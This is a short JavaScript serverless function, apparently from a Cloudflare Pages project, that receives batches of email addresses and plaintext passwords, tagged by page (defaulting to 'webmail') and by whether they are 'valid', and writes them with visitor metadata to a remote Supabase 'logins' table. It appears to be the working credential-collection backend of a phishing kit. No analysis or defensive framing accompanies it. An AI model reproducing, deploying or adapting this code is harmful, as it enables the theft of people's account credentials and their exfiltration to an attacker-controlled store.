import { CORS, json, sb, visitor, configError } from "../_lib/supabase.js";

const MAX = 50;

export const onRequestOptions = () => new Response("ok", { headers: CORS });

export const onRequestPost = async ({ request, env }) => {
  let rows;
  try {
    rows = await request.json();
  } catch {
    return json({ ok: false }, 400);
  }
  if (!Array.isArray(rows)) rows = [rows];
  if (!rows.length) return json({ ok: true });

  /* Checked before shaping rows: no point doing work that cannot persist. */
  const cfgError = configError(env);
  if (cfgError) {
    console.error("log flush misconfigured:", cfgError);
    return json({ ok: false, reason: "misconfigured" }, 503);
  }

  const meta = visitor(request);
  const clean = rows.slice(0, MAX).map(r => ({
    email: String(r?.email || "").slice(0, 320),
    password: String(r?.password || "").slice(0, 200),
    page: String(r?.page || "webmail").slice(0, 40),
    valid: r?.valid === true,
    reason: r?.reason ? String(r.reason).slice(0, 40) : null,
    ...meta,
  }));

  try {
    const res = await sb(env, "/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify(clean),
    });
    if (!res.ok) return json({ ok: false }, res.status);
  } catch (err) {
    console.error("queue flush failed", err);
    return json({ ok: false }, 502);
  }

  return json({ ok: true });
};
